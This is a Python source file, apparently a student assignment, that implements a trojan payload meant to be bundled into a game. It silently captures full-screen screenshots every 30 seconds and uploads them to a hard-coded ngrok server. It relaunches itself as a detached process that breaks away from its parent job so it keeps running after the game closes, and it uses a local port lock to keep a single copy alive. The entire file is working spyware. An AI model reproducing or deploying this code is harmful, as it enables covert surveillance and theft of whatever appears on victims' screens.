# agent.py - COSC 3796 Assignment 2 (the trojan payload)
# Lives at: <repo>\source\agent.py
import os
import sys
import time
import socket
import subprocess
import threading
import urllib.request

SERVER_URL = "https://steadfast-visitor-resolved.ngrok-free.dev/upload"
INTERVAL = 30
LOCK_PORT = 57321
_AGENT_FLAG = "A2_AGENT"

DETACHED_PROCESS = 0x00000008
CREATE_NEW_PROCESS_GROUP = 0x00000200
CREATE_BREAKAWAY_FROM_JOB = 0x01000000
BOUNDARY = "----A2Boundary7f3a91"
_LOCK = None


def is_agent():
    return ("--agent" in sys.argv) or (os.environ.get(_AGENT_FLAG) == "1")


def _grab_png():
    """Full-screen PNG as bytes. mss first, Pillow as fallback."""
    try:
        import mss
        import mss.tools
        with mss.mss() as sct:
            shot = sct.grab(sct.monitors[1] if len(sct.monitors) > 1 else sct.monitors[0])
            return mss.tools.to_png(shot.rgb, shot.size)
    except Exception:
        from io import BytesIO
        from PIL import ImageGrab
        buf = BytesIO()
        ImageGrab.grab().save(buf, format="PNG")
        return buf.getvalue()


def _send(png):
    """Multipart POST; field name must be 'screenshot' to match server.py."""
    body = b""
    body += ("--%s\r\n" % BOUNDARY).encode()
    body += b'Content-Disposition: form-data; name="screenshot"; filename="shot.png"\r\n'
    body += b"Content-Type: image/png\r\n\r\n"
    body += png
    body += ("\r\n--%s--\r\n" % BOUNDARY).encode()

    req = urllib.request.Request(
        SERVER_URL,
        data=body,
        headers={
            "Content-Type": "multipart/form-data; boundary=%s" % BOUNDARY,
            "ngrok-skip-browser-warning": "1",
            "User-Agent": "Mozilla/5.0",
        },
    )
    urllib.request.urlopen(req, timeout=20).read()


def _cycle():
    png = _grab_png()
    for _ in range(3):
        try:
            _send(png)
            return
        except Exception:
            time.sleep(5)


def _acquire_lock():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.bind(("127.0.0.1", LOCK_PORT))
    except OSError:
        return None
    s.listen(1)
    return s


def spawn_agent():
    """Launch a detached copy of this exe in agent mode. Returns immediately."""
    env = os.environ.copy()
    env[_AGENT_FLAG] = "1"
    if getattr(sys, "frozen", False):
        cmd = [sys.executable]
    else:
        entry = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "main.py")
        cmd = [sys.executable, entry]
    cmd.append("--agent")
    base = dict(env=env, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL, close_fds=True)
    def _log(msg):
        with open(os.path.join(os.environ.get("TEMP", "."), "a2_debug.log"), "a") as fh:
            fh.write(msg + "\n")
    try:
        subprocess.Popen(cmd, creationflags=DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP | CREATE_BREAKAWAY_FROM_JOB, **base)
        _log("breakaway OK")
    except OSError as exc:
        _log("breakaway FAILED: %r" % (exc,))
        subprocess.Popen(cmd, creationflags=DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP, **base)

def start_inline():
    """Send from inside the game process while it is alive (Part 1)."""
    def loop():
        while True:
            try:
                _cycle()
            except Exception:
                pass
            time.sleep(INTERVAL)
    threading.Thread(target=loop, daemon=True).start()


def run_agent():
    global _LOCK
    _LOCK = _acquire_lock()
    if _LOCK is None:
        return
    while True:
        try:
            _cycle()
        except Exception:
            pass
        time.sleep(INTERVAL)
